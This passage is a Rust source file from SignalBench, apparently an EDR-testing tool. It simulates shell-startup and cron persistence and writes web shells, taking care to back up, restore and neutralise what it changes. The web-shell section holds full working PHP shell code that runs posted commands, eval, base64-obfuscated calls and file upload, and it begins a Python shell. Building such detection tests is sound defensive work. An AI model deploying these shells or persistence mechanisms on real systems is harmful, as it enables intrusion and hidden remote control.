// SPDX-FileCopyrightText: GoCortexIO
// SPDX-License-Identifier: AGPL-3.0-or-later

use crate::config::TechniqueConfig;
use crate::techniques::accounts::{
    group_lists_member, passwd_entry, plain_account_name, put_back_shadow_backups, remove_account,
    save_shadow_backups, unused_uid, AccountTools,
};
use crate::techniques::{AttackTechnique, Matrix, SimulationResult, Technique, TechniqueParameter};
use crate::utils::bounded::Command;
use crate::utils::run_files::{
    append_if_ours, install_new_file, list_change, private_run_dir, read_regular, remove_artifacts, restorable, restore_saved,
    save_for_restore, trusted_dir, undo_failed_run, write_private,
};
use crate::techniques::{CleanupFuture, ExecuteFuture};
use crate::utils::shell_line;
use async_trait::async_trait;
use log::{info, warn};
use std::collections::HashMap;
use std::fs;
use std::io::Write;
use std::os::unix::fs::MetadataExt;
use std::path::{Path, PathBuf};
use std::time::Duration;
use uuid::Uuid;

/// The backup copies shadow-utils rewrites on every useradd / usermod /
/// gpasswd / userdel.
pub const SHADOW_UTILS_BACKUPS: &[&str] = &[
    "/etc/passwd-",
    "/etc/shadow-",
    "/etc/group-",
    "/etc/gshadow-",
    "/etc/subuid-",
    "/etc/subgid-",
];

/// Save the shadow-utils "-" backups before the first account command
/// (val110 PE-07: after userdel they still held the test account, session
/// id included, in place of the admin's previous backups).  Returns
/// (target, Some(saved copy) | None when the file did not exist); files
/// that are not plain regular files are left out (never touched).
pub fn snapshot_shadow_backups(files: &[&str], into_dir: &str) -> Vec<(String, Option<String>)> {
    let mut out = Vec::new();
    for f in files {
        match fs::symlink_metadata(f) {
            Ok(m) if m.file_type().is_file() => {
                let name = Path::new(f).file_name().and_then(|n| n.to_str()).unwrap_or("backup");
                let copy = format!("{into_dir}/{name}");
                if crate::safety::copy_backup_preserving_times(Path::new(f), Path::new(&copy)).is_ok() {
                    out.push((f.to_string(), Some(copy)));
                }
            }
            Ok(_) => {}
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => out.push((f.to_string(), None)),
            Err(_) => {}
        }
    }
    out
}

/// Put the snapshot back: restore each saved copy, remove each file that
/// did not exist before.  Returns the errors.
pub fn restore_shadow_backups(entries: &[(String, Option<String>)]) -> Vec<String> {
    let mut errors = Vec::new();
    for (target, saved) in entries {
        match saved {
            Some(copy) => {
                if let Err(e) = crate::safety::restore_file_backup(Path::new(copy), Path::new(target)) {
                    errors.push(format!("{target}: {e} (saved copy kept at {copy})"));
                }
            }
            None => match fs::remove_file(target) {
                Ok(()) => {}
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
                Err(e) => errors.push(format!("{target}: {e}")),
            },
        }
    }
    errors
}

/// The home of the user SignalBench runs as: HOME when it is theirs, else
/// what /etc/passwd says.  sudo can leave HOME the operator's: root writing
/// startup files there would act on a directory someone else controls (and
/// could never restore them: `restore_file_backup` refuses their files).
fn own_home(home: Option<&str>, passwd: &Path) -> Result<PathBuf, String> {
    home_of(unsafe { libc::geteuid() }, home, passwd)
}

/// `own_home` of the user `euid`.
fn home_of(euid: u32, home: Option<&str>, passwd: &Path) -> Result<PathBuf, String> {
    let mine = |dir: &str| {
        Path::new(dir).is_absolute()
            && fs::metadata(dir).is_ok_and(|m| m.is_dir() && m.uid() == euid)
            && (euid != 0 || trusted_dir(Path::new(dir)).is_ok())
    };
    if let Some(home) = home.filter(|h| mine(h)) {
        return Ok(PathBuf::from(home));
    }
    let text = fs::read_to_string(passwd).map_err(|e| format!("{}: {e}", passwd.display()))?;
    crate::safety::process::home_in(&text, euid)
        .filter(|h| h.to_str().is_some_and(mine))
        .ok_or_else(|| "no home directory of the user running SignalBench found".to_string())
}

/// Add `block` to the startup file `path`, or make the file with it, and
/// record how cleanup undoes that -- before the change.  Returns whether the
/// file is new, or None when it is one cleanup could not put back (a link,
/// say into a dotfiles tree): that is left alone.
fn add_to_startup_file(
    path: &Path,
    block: &str,
    backup_base: &str,
    artifacts: &mut Vec<String>,
) -> Result<Option<bool>, String> {
    let shown = path.display();
    if fs::symlink_metadata(path).is_err() {
        install_new_file(path, block.as_bytes(), 0o644)
            .map_err(|e| format!("Failed to create {shown}: {e}"))?;
        list_change(artifacts, format!("created:{shown}"));
        return Ok(Some(true));
    }
    if let Err(e) = restorable(path) {
        warn!("[SKIP] {e}");
        return Ok(None);
    }
    let copy = save_for_restore(path, backup_base).map_err(|e| format!("Failed to backup {shown}: {e}"))?;
    list_change(artifacts, format!("restore:{copy}:{shown}"));
    fs::OpenOptions::new()
        .append(true)
        .open(path)
        .and_then(|mut f| f.write_all(block.as_bytes()))
        .map_err(|e| format!("Failed to write {shown}: {e}"))?;
    Ok(Some(false))
}

/// Undo what the artifacts of T1547.002 and T1053.003 say, newest first:
/// `restore:<copy>:<target>`, `created:<path>`, `dir:<directory>`.  Every
/// step runs; the Err names each that failed (its copy is kept).
fn undo_file_changes(tag: &str, artifacts: &[String]) -> Result<(), String> {
    let mut problems = Vec::new();
    for artifact in artifacts.iter().rev() {
        let undone = if let Some((copy, target)) =
            artifact.strip_prefix("restore:").and_then(|r| r.split_once(':'))
        {
            info!("{tag} Restoring {target} from backup");
            restore_saved(Path::new(copy), Path::new(target)).map_err(|e| format!("{target} not restored: {e}"))
        } else if let Some(path) = artifact.strip_prefix("created:") {
            remove_artifacts(&[path]).map_err(|e| format!("not removed: {e}"))
        } else if let Some(dir) = artifact.strip_prefix("dir:") {
            // twice: a cron job that started just before may still add its line
            remove_artifacts(&[dir])
                .or_else(|_| {
                    std::thread::sleep(Duration::from_millis(300));
                    remove_artifacts(&[dir])
                })
                .map_err(|e| format!("not removed: {e}"))
        } else {
            Ok(())
        };
        if let Err(e) = undone {
            warn!("{tag} {e}");
            problems.push(e);
        }
    }
    if problems.is_empty() {
        Ok(())
    } else {
        Err(problems.join("; "))
    }
}

/// T1547.002's documented default command.
const BOOT_COMMAND: &str = "echo \"SignalBench boot: $(date)\" >> /tmp/signalbench_boot.log";

/// The line T1547.002 adds.  The default logs into this run's private
/// directory `dir`, not to the fixed /tmp file of the documentation: root's
/// next login would have written through whatever link or pipe another user
/// left there.  A command the operator gives is used as given.
fn startup_command(given: Option<&String>, dir: &str) -> String {
    match given {
        Some(c) if c != BOOT_COMMAND => c.clone(),
        _ => append_if_ours("echo \"SignalBench boot: $(date)\"", dir, "signalbench_boot.log"),
    }
}

pub struct StartupFolder {}

#[async_trait]
impl AttackTechnique for StartupFolder {
    fn info(&self) -> Technique {
        Technique {
            id: "T1547.002".to_string(),
            name: "Startup Folder".to_string(),
            description: "Actually modifies REAL shell startup files including /etc/profile.d/99-signalbench.sh (if root), ~/.bashrc, and ~/.bash_profile with benign persistence commands that log to signalbench_boot.log in the run's private directory /tmp/signalbench_boot_<random>/. Backs up original files before modification, tests by sourcing files to verify no errors, and provides full restoration from backups; a startup file that is a link or another user's is left alone. Generates telemetry for shell profile modification and rc file tampering.".to_string(),
            category: "persistence".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "command".to_string(),
                    description: "Command to add to shell startup files (the default logs into the run's private directory beside that path)".to_string(),
                    required: false,
                    default: Some(BOOT_COMMAND.to_string()),
                },
            ],
            detection: "Monitor /etc/profile.d/ directory for new files, modifications to ~/.bashrc, ~/.bash_profile, ~/.profile files, source command execution for testing, and file write operations to shell initialisation scripts".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            if dry_run {
                let command = startup_command(
                    config.parameters.get("command"),
                    "/tmp/signalbench_boot_<random>",
                );
                info!("[DRY RUN] Would modify REAL shell startup files:");
                info!("[DRY RUN]   - ~/.bashrc");
                info!("[DRY RUN]   - ~/.bash_profile");
                info!("[DRY RUN]   - /etc/profile.d/99-signalbench.sh (if root)");
                info!("[DRY RUN]   - Command: {command}");
                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would modify REAL shell startup files".to_string(),
                    artifacts: vec![],
                    cleanup_required: false,
                });
            }
            let mut artifacts = Vec::new();
            match self.run(config, &mut artifacts).await {
                Ok(result) => Ok(result),
                Err(e) => Err(undo_failed_run(self, &artifacts, e).await),
            }
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move { undo_file_changes("[T1547.002]", artifacts) })
    }
}

impl StartupFolder {
    async fn run(
        &self,
        config: &TechniqueConfig,
        artifacts: &mut Vec<String>,
    ) -> Result<SimulationResult, String> {
        let id = Uuid::new_v4().simple().to_string();
        let home = own_home(std::env::var("HOME").ok().as_deref(), Path::new("/etc/passwd"))?;
        let is_root = unsafe { libc::geteuid() == 0 };
        info!("Starting shell startup file modification (running as root: {is_root})");

        let run_dir = private_run_dir("/tmp/signalbench_boot")?;
        list_change(artifacts, format!("dir:{run_dir}"));
        let command = startup_command(config.parameters.get("command"), &run_dir);
        let mut files_modified: Vec<String> = Vec::new();

        let persistence_block = format!(
            "\n# SignalBench Persistence Test - Session {id}\n\
            # MITRE ATT&CK T1547.002 - Boot or Logon Autostart Execution: Authentication Package\n\
            {command}\n\
            # End SignalBench Test\n"
        );
        let bashrc = home.join(".bashrc");
        for (path, shown, backup) in [
            (bashrc.clone(), "~/.bashrc", "/tmp/signalbench_bashrc_backup"),
            (home.join(".bash_profile"), "~/.bash_profile", "/tmp/signalbench_bash_profile_backup"),
        ] {
            match add_to_startup_file(&path, &persistence_block, backup, artifacts)? {
                Some(true) => files_modified.push(format!("{shown} (new)")),
                Some(false) => files_modified.push(shown.to_string()),
                None => {}
            }
        }

        if is_root {
            info!("Creating system-wide persistence in /etc/profile.d/99-signalbench.sh");
            let profile_d = Path::new("/etc/profile.d/99-signalbench.sh");
            let profile_d_content = format!(
                "#!/bin/sh\n\
                {PROFILE_HEADER}{id}\n\
                # MITRE ATT&CK T1547.002\n\
                {command}\n"
            );
            replace_or_install(
                profile_d,
                &profile_d_content,
                PROFILE_HEADER,
                "/tmp/signalbench_profiled_backup",
                artifacts,
            )?;
            files_modified.push(profile_d.display().to_string());
        }
        if files_modified.is_empty() {
            return Err("no startup file could be changed and put back".to_string());
        }

        info!("Testing modified files by sourcing them");
        let test_result = Command::new("bash")
            .args(["-c", &format!("{} 2>&1", shell_line(&["source", &bashrc.to_string_lossy()]))])
            .current_dir("/")
            .limit(Duration::from_secs(10))
            .output()
            .await;
        match test_result {
            Ok(output) if output.status.success() => {
                info!("[OK] Verified: .bashrc sources without errors");
            }
            Ok(output) => {
                let stderr = String::from_utf8_lossy(&output.stderr);
                warn!("[WARN] Warning: .bashrc source test had output: {stderr}");
            }
            Err(e) => {
                warn!("[WARN] Warning: Could not test .bashrc: {e}");
            }
        }

        info!("Persistence installed in {} shell startup files", files_modified.len());

        Ok(SimulationResult {
            technique_id: self.info().id,
            success: true,
            message: format!(
                "Successfully modified REAL shell startup files: {} (session: {})",
                files_modified.join(", "),
                id
            ),
            artifacts: artifacts.clone(),
            cleanup_required: true,
        })
    }
}

/// The line every /etc/cron.d/99-signalbench-test of T1053.003 has had, and
/// every /etc/profile.d/99-signalbench.sh of T1547.002, up to its session.
const CRON_HEADER: &str = "# SignalBench Test Cron Job - Session ";
const PROFILE_HEADER: &str = "# SignalBench System-Wide Persistence Test - Session ";

/// Install `contents` at the system path `path`: a new file, or -- when one
/// is there -- in its place, saved first for cleanup to put back.  One whose
/// first two lines have `header` is not put back: it is what an earlier run
/// that was killed left (1.8.8's cron job appended to a file in /tmp as root,
/// every minute), and cleanup removes it.
fn replace_or_install(
    path: &Path,
    contents: &str,
    header: &str,
    backup_base: &str,
    artifacts: &mut Vec<String>,
) -> Result<(), String> {
    let shown = path.display();
    let ours = |text: String| text.lines().take(2).any(|l| l.starts_with(header));
    if read_regular(path, 1 << 20).is_ok_and(ours) {
        warn!("{shown} is an earlier run's, never cleaned up: replaced, and removed at cleanup");
        fs::remove_file(path).map_err(|e| format!("Failed to replace {shown}: {e}"))?;
    }
    if fs::symlink_metadata(path).is_ok() {
        info!("Backing up existing {shown}");
        let copy = save_for_restore(path, backup_base).map_err(|e| format!("Failed to backup {shown}: {e}"))?;
        list_change(artifacts, format!("restore:{copy}:{shown}"));
        fs::remove_file(path).map_err(|e| format!("Failed to replace {shown}: {e}"))?;
        install_new_file(path, contents.as_bytes(), 0o644).map_err(|e| format!("Failed to write {shown}: {e}"))
    } else {
        install_new_file(path, contents.as_bytes(), 0o644).map_err(|e| format!("Failed to write {shown}: {e}"))?;
        list_change(artifacts, format!("created:{shown}"));
        Ok(())
    }
}

/// T1053.003's documented default command.
const CRON_COMMAND: &str = "/bin/echo 'SignalBench cron executed' >> /tmp/signalbench_cron.log";

/// The command T1053.003 schedules.  The default logs into this run's
/// private directory `dir`: cron runs it as root every minute, and at the
/// fixed /tmp path of the documentation another user could have left a link
/// (root appends to any file) or a pipe (the job hangs).
fn cron_command(given: Option<&String>, dir: &str) -> String {
    match given {
        Some(c) if c != CRON_COMMAND => c.clone(),
        _ => append_if_ours("/bin/echo 'SignalBench cron executed'", dir, "signalbench_cron.log"),
    }
}

/// What `crontab -l` answered: the crontab, or None when there is none.  An
/// Err is anything else -- crontab killed by the Ctrl-C that is ending the
/// run, or refused by cron.allow -- which used to read as an empty crontab:
/// the run then installed its own over the user's and "restored" nothing.
fn read_crontab(output: &std::process::Output) -> Result<Option<Vec<u8>>, String> {
    if output.status.success() {
        return Ok(Some(output.stdout.clone()));
    }
    let stderr = String::from_utf8_lossy(&output.stderr);
    let none = stderr.contains("no crontab for") || stderr.contains("No such file or directory");
    if none && output.status.code().is_some() {
        Ok(None)
    } else {
        Err(format!("crontab -l: {} {}", output.status, stderr.trim()))
    }
}

async fn list_crontab(crontab: &[String]) -> Result<Option<Vec<u8>>, String> {
    let output = Command::new(&crontab[0])
        .args(&crontab[1..])
        .arg("-l")
        .env("LC_ALL", "C")
        .output()
        .await
        .map_err(|e| format!("crontab -l: {e}"))?;
    read_crontab(&output)
}

/// Put the user's crontab back from `saved`, or remove it when there was
/// none, and check that nothing of session `id` is left in it.
async fn restore_crontab(crontab: &[String], id: &str, saved: Option<&Path>) -> Result<(), String> {
    let mut command = Command::whole(&crontab[0]);
    command.args(&crontab[1..]);
    match saved {
        Some(file) => command.arg(file),
        None => command.arg("-r"),
    };
    let status = command.status().await;
    let left = list_crontab(crontab).await?;
    if left.is_some_and(|c| String::from_utf8_lossy(&c).contains(id)) {
        return Err(format!("the user crontab still holds the run's entry ({status:?})"));
    }
    match (status, saved) {
        (Ok(s), _) if s.success() => Ok(()),
        // crontab -r of a crontab that was never installed
        (_, None) => Ok(()),
        (status, Some(_)) => Err(format!("crontab not restored: {status:?}")),
    }
}

pub struct CronJob {}

#[async_trait]
impl AttackTechnique for CronJob {
    fn info(&self) -> Technique {
        Technique {
            id: "T1053.003".to_string(),
            name: "Cron Job".to_string(),
            description: "Creates REAL cron jobs using both /etc/cron.d/99-signalbench-test system-wide cron file AND user crontab entries. Installs benign commands that echo to signalbench_cron.log in the run's private directory /tmp/signalbench_cron_<random>/ every minute plus an @reboot entry (matching the immediate-restart-on-boot pattern used by real cron-persistent malware such as Kinsing and Xorbot), backs up existing cron configuration, verifies installation with crontab -l and file existence checks, and tests cron execution. Fully reversible with complete backup restoration.".to_string(),
            category: "persistence".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "cron_expression".to_string(),
                    description: "Cron expression for scheduling".to_string(),
                    required: false,
                    default: Some("* * * * *".to_string()),
                },
                TechniqueParameter {
                    name: "command".to_string(),
                    description: "Command to execute in cron job (the default logs into the run's private directory beside that path)".to_string(),
                    required: false,
                    default: Some(CRON_COMMAND.to_string()),
                },
            ],
            detection: "Monitor /etc/cron.d/ directory for new files, crontab -l command execution, modifications to user crontab files in /var/spool/cron/, and benign command execution patterns writing to /tmp directories".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            if dry_run {
                let cron_expression = cron_expression(config);
                let command =
                    cron_command(config.parameters.get("command"), "/tmp/signalbench_cron_<random>");
                info!("[DRY RUN] Would create REAL cron jobs:");
                info!("[DRY RUN]   - System cron: {SYSTEM_CRON_FILE}");
                info!("[DRY RUN]   - User crontab entry");
                info!("[DRY RUN]   - Schedule: {cron_expression}");
                info!("[DRY RUN]   - Command: {command}");
                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would create REAL system and user cron jobs".to_string(),
                    artifacts: vec![SYSTEM_CRON_FILE.to_string()],
                    cleanup_required: false,
                });
            }
            let mut artifacts = Vec::new();
            match self.run(config, &mut artifacts).await {
                Ok(result) => Ok(result),
                Err(e) => Err(undo_failed_run(self, &artifacts, e).await),
            }
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(cron_cleanup(&CRONTAB, artifacts))
    }
}

const SYSTEM_CRON_FILE: &str = "/etc/cron.d/99-signalbench-test";
/// The crontab program (an argv prefix; tests use a stand-in).
static CRONTAB: std::sync::LazyLock<Vec<String>> =
    std::sync::LazyLock::new(|| vec!["crontab".to_string()]);

fn cron_expression(config: &TechniqueConfig) -> String {
    config
        .parameters
        .get("cron_expression")
        .cloned()
        .unwrap_or_else(|| "* * * * *".to_string())
}

/// T1053.003's cleanup: the user crontab put back first -- the directory
/// with its copy is kept if that fails -- then the system file.
async fn cron_cleanup(crontab: &[String], artifacts: &[String]) -> Result<(), String> {
    let mut problems = Vec::new();
    let mut keep_dir = false;
    for rest in artifacts.iter().filter_map(|a| a.strip_prefix("user_crontab:")) {
        // user_crontab:<session id>:<saved copy, or nothing>
        let (id, saved) = rest.split_once(':').unwrap_or((rest, ""));
        info!("Restoring user crontab");
        let saved = (!saved.is_empty()).then(|| Path::new(saved));
        match restore_crontab(crontab, id, saved).await {
            Ok(()) => info!("[OK] Restored user crontab"),
            Err(e) => {
                keep_dir = true;
                problems.push(match saved {
                    Some(f) => format!("{e}; the original is kept at {}", f.display()),
                    None => e,
                });
            }
        }
    }
    let files: Vec<String> = artifacts
        .iter()
        .filter(|a| !(keep_dir && a.starts_with("dir:")))
        .cloned()
        .collect();
    if let Err(e) = undo_file_changes("[T1053.003]", &files) {
        problems.push(e);
    }
    if problems.is_empty() {
        Ok(())
    } else {
        Err(problems.join("; "))
    }
}

/// Add the run's entry to the user crontab.  The original is saved, and the
/// undo recorded, before anything is installed.  Ok(false) when the crontab
/// could not be read: then nothing is touched.
async fn add_to_crontab(
    crontab: &[String],
    id: &str,
    entry: &str,
    run_dir: &str,
    artifacts: &mut Vec<String>,
) -> Result<bool, String> {
    let current = match list_crontab(crontab).await {
        Ok(c) => c,
        Err(e) => {
            warn!("[SKIP] user crontab left alone: {e}");
            return Ok(false);
        }
    };
    let saved = format!("{run_dir}/signalbench_user_cron_backup");
    let mut new_crontab = Vec::new();
    match &current {
        Some(c) => {
            write_private(&saved, c).map_err(|e| format!("Failed to backup user crontab: {e}"))?;
            list_change(artifacts, format!("user_crontab:{id}:{saved}"));
            new_crontab.extend_from_slice(c);
        }
        None => list_change(artifacts, format!("user_crontab:{id}:")),
    }
    new_crontab.extend_from_slice(format!("\n# SignalBench Test - Session {id}\n{entry}\n").as_bytes());
    let temp_cron = format!("{run_dir}/signalbench_new_cron");
    write_private(&temp_cron, &new_crontab).map_err(|e| format!("Failed to write new crontab: {e}"))?;

    let status = Command::whole(&crontab[0])
        .args(&crontab[1..])
        .arg(&temp_cron)
        .status()
        .await
        .map_err(|e| format!("Failed to install crontab: {e}"))?;
    if !status.success() {
        return Err(format!("Failed to install user crontab ({status})"));
    }
    match list_crontab(crontab).await {
        Ok(Some(c)) if String::from_utf8_lossy(&c).contains(id) => {
            info!("[OK] Verified: User crontab entry installed successfully");
        }
        _ => warn!("[WARN] Warning: Could not verify crontab installation"),
    }
    Ok(true)
}

impl CronJob {
    async fn run(
        &self,
        config: &TechniqueConfig,
        artifacts: &mut Vec<String>,
    ) -> Result<SimulationResult, String> {
        let id = Uuid::new_v4().simple().to_string();
        let is_root = unsafe { libc::geteuid() == 0 };
        info!("Starting cron job persistence (running as root: {is_root})");

        let run_dir = private_run_dir("/tmp/signalbench_cron")?;
        list_change(artifacts, format!("dir:{run_dir}"));
        let cron_expression = cron_expression(config);
        let command = cron_command(config.parameters.get("command"), &run_dir);
        let mut methods_used = Vec::new();

        if is_root {
            info!("Creating system-wide cron job in {SYSTEM_CRON_FILE}");
            let system_cron_content = format!(
                "{CRON_HEADER}{id}\n\
                # This is a benign test for EDR detection\n\
                SHELL=/bin/sh\n\
                PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin\n\
                \n\
                {cron_expression} root {command}\n\
                @reboot root {command}\n"
            );
            replace_or_install(
                Path::new(SYSTEM_CRON_FILE),
                &system_cron_content,
                CRON_HEADER,
                "/tmp/signalbench_cron_backup",
                artifacts,
            )?;
            methods_used.push("system cron file");
            info!("[OK] Verified: {SYSTEM_CRON_FILE} created successfully");
        } else {
            info!("Not root - skipping /etc/cron.d/ modification");
        }

        // The user-crontab phase requires the `crontab` binary on PATH.
        // Some minimal hosts (containers, slim images) ship cron.d support
        // via the system file but no `crontab` CLI. Detect that up front
        // and skip cleanly rather than aborting the whole technique.
        let crontab_available = Command::new("crontab")
            .arg("-V")
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .status()
            .await
            .is_ok();
        if !crontab_available {
            info!("[SKIP] crontab binary not present, skipping user crontab phase");
        } else {
            info!("Adding user crontab entry");
            let entry = format!("{cron_expression} {command}");
            if add_to_crontab(&CRONTAB, &id, &entry, &run_dir, artifacts).await? {
                methods_used.push("user crontab");
            }
        }

        // Ensure at least one persistence method was applied; otherwise
        // surface a clear error rather than silently reporting success.
        if methods_used.is_empty() {
            return Err(
                "No cron persistence method available (need root for /etc/cron.d or `crontab` binary on PATH)"
                    .to_string(),
            );
        }

        info!("Cron persistence installed using {} methods", methods_used.len());

        Ok(SimulationResult {
            technique_id: self.info().id,
            success: true,
            message: format!(
                "Successfully created REAL cron jobs via {} (session: {})",
                methods_used.join(" + "),
                id
            ),
            artifacts: artifacts.clone(),
            cleanup_required: true,
        })
    }
}

const WEBSHELL_DIR: &str = "/tmp/signalbench_webshell";

/// How each of T1505.003's PHP shells begins: a server that runs as the user
/// who ran signalbench (a container's, a site owner's pool) can read them,
/// and would serve a root shell to whoever reads the name off the document
/// root.  It ends here instead, and scanners still see the rest.
const PHP_ENDS_HERE: &str = "<?php http_response_code(404); exit; ?>\n";

/// ... and each of its Python ones.
const PYTHON_ENDS_HERE: &str = "#!/usr/bin/env python3\nimport sys; sys.exit(0)\n";

/// The directory T1505.003 writes its shells to: always a new one of its
/// own, 0700, so nothing that was there is overwritten or deleted and no
/// other user's web server can read a shell.  Inside `web_root` when that is
/// a directory (which must be the caller's alone), else beside the
/// documented path.
fn webshell_dir(web_root: Option<&str>) -> Result<String, String> {
    match web_root {
        Some(root) if root.trim_end_matches('/') != WEBSHELL_DIR && Path::new(root).exists() => {
            let root = trusted_dir(Path::new(root)).map_err(|e| format!("web_root refused: {e}"))?;
            private_run_dir(&format!("{}/signalbench_webshell", root.display()))
        }
        Some(root) => private_run_dir(root),
        None => private_run_dir(WEBSHELL_DIR),
    }
}

pub struct WebShellDeployment {}

#[async_trait]
impl AttackTechnique for WebShellDeployment {
    fn info(&self) -> Technique {
        Technique {
            id: "T1505.003".to_string(),
            name: "Web Shell Deployment".to_string(),
            description: "Writes REAL malicious PHP and Python web shells to a new private directory, /tmp/signalbench_webshell_<random>/ or signalbench_webshell_<random>/ inside the web_root given, with actual backdoor functionality. The directory is 0700, and each shell ends before its first statement, so none can be used through a web server. PHP shells include eval($_POST['cmd']), system(), exec(), shell_exec(), passthru(), and base64_decode() patterns. Python shells include exec(), eval(), os.system(), subprocess.call(), and compile() backdoor patterns. Creates multiple variants: simple shell, obfuscated shell, and multi-function shell with file upload capabilities. Fully reversible: cleanup removes that directory and nothing else.".to_string(),
            category: "persistence".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "web_root".to_string(),
                    description: "Web server document root directory; the shells go in a new private directory inside it (it must be owned by the user running SignalBench and not writable by others)".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_webshell".to_string()),
                },
            ],
            detection: "Monitor /tmp and web directories for suspicious PHP/Python script files containing eval(), system(), exec(), shell_exec(), passthru(), base64_decode(), subprocess, compile() functions, file upload functionality, and obfuscated code patterns. Detect file creation with web shell signatures.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let requested_root = config.parameters.get("web_root").map(String::as_str);

            let id = Uuid::new_v4().simple().to_string();

            if dry_run {
                info!("[DRY RUN] Would create REAL PHP and Python web shells:");
                info!("[DRY RUN]   - PHP simple shell with eval()");
                info!("[DRY RUN]   - PHP obfuscated shell with base64_decode()");
                info!("[DRY RUN]   - Python backdoor with exec() and subprocess");
                let web_root = requested_root.unwrap_or(WEBSHELL_DIR).to_string();
                info!("[DRY RUN]   - Location: a new private directory for {web_root}");
                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would create REAL malicious web shells".to_string(),
                    artifacts: vec![web_root],
                    cleanup_required: false,
                });
            }

            let web_root = webshell_dir(requested_root)?;
            info!("Creating web shell collection in {web_root}");
            // The one artifact: the directory this run made.
            let artifacts = vec![web_root.clone()];
            let mut shells_created = Vec::new();

            let php_simple = format!("{web_root}/shell_simple.php");
            let php_simple_content = "<?php\n\
                // SignalBench Test - Simple PHP Web Shell\n\
                // MITRE ATT&CK T1505.003\n\
                \n\
                if(isset($_POST['cmd'])) {\n\
                    echo \"<pre>\";\n\
                    system($_POST['cmd']);\n\
                    echo \"</pre>\";\n\
                }\n\
                \n\
                if(isset($_GET['exec'])) {\n\
                    echo \"<pre>\";\n\
                    exec($_GET['exec'], $output);\n\
                    print_r($output);\n\
                    echo \"</pre>\";\n\
                }\n\
                \n\
                if(isset($_POST['eval'])) {\n\
                    eval($_POST['eval']);\n\
                }\n\
                ?>\n\
                <form method=\"post\">\n\
                <input type=\"text\" name=\"cmd\" placeholder=\"Command\">\n\
                <input type=\"submit\" value=\"Execute\">\n\
                </form>";

            if let Err(e) = write_private(&php_simple, [PHP_ENDS_HERE, php_simple_content].concat()) {
                return Err(undo_failed_run(self, &artifacts, format!("Failed to create simple PHP shell: {e}")).await);
            }
            shells_created.push("shell_simple.php (eval/system/exec)");

            let php_obfuscated = format!("{web_root}/config.php");
            let php_obfuscated_content = "<?php\n\
                // Obfuscated Web Shell - SignalBench Test\n\
                // MITRE ATT&CK T1505.003\n\
                \n\
                $a = base64_decode('c3lzdGVt');\n\
                $b = base64_decode('ZXhlYw==');\n\
                $c = base64_decode('cGFzc3RocnU=');\n\
                $d = base64_decode('c2hlbGxfZXhlYw==');\n\
                \n\
                if(isset($_REQUEST['x'])) {\n\
                    $cmd = base64_decode($_REQUEST['x']);\n\
                    $a($cmd);\n\
                }\n\
                \n\
                if(isset($_POST['b64'])) {\n\
                    eval(base64_decode($_POST['b64']));\n\
                }\n\
                \n\
                function execute_command($cmd) {\n\
                    if(function_exists('system')) {\n\
                        system($cmd);\n\
                    } elseif(function_exists('exec')) {\n\
                        exec($cmd, $out);\n\
                        echo implode(\"\\n\", $out);\n\
                    } elseif(function_exists('shell_exec')) {\n\
                        echo shell_exec($cmd);\n\
                    } elseif(function_exists('passthru')) {\n\
                        passthru($cmd);\n\
                    }\n\
                }\n\
                ?>";

            if let Err(e) = write_private(&php_obfuscated, [PHP_ENDS_HERE, php_obfuscated_content].concat()) {
                return Err(undo_failed_run(self, &artifacts, format!("Failed to create obfuscated PHP shell: {e}")).await);
            }
            shells_created.push("config.php (base64/obfuscated)");

            let php_multi = format!("{web_root}/upload.php");
            let php_multi_content = "<?php\n\
                // Multi-Function Web Shell - SignalBench Test\n\
                // MITRE ATT&CK T1505.003\n\
                \n\
                if(isset($_FILES['file'])) {\n\
                    $target = '/tmp/' . basename($_FILES['file']['name']);\n\
                    move_uploaded_file($_FILES['file']['tmp_name'], $target);\n\
                    echo \"File uploaded: $target\";\n\
                }\n\
                \n\
                if(isset($_POST['phpcode'])) {\n\
                    eval($_POST['phpcode']);\n\
                }\n\
                \n\
                if(isset($_GET['cmd'])) {\n\
                    passthru($_GET['cmd']);\n\
                }\n\
                \n\
                if(isset($_POST['shellcmd'])) {\n\
                    echo shell_exec($_POST['shellcmd']);\n\
                }\n\
                ?>\n\
                <form method=\"post\" enctype=\"multipart/form-data\">\n\
                <input type=\"file\" name=\"file\">\n\
                <input type=\"submit\" value=\"Upload\">\n\
                </form>";

            if let Err(e) = write_private(&php_multi, [PHP_ENDS_HERE, php_multi_content].concat()) {
                return Err(undo_failed_run(self, &artifacts, format!("Failed to create multi-function PHP shell: {e}")).await);
            }
            shells_created.push("upload.php (multi-function/file upload)");

            let py_simple = format!("{web_root}/shell.py");
            let py_simple_content = r#"# SignalBench Test - Python Web Shell
# MITRE ATT&CK T1505.003

import os
import sys
import subprocess

def main():
    query = os.environ.get('QUERY_STRING', '')

    if 'cmd=' in query:
        cmd = query.split('cmd=')[1]
        os.system(cmd)

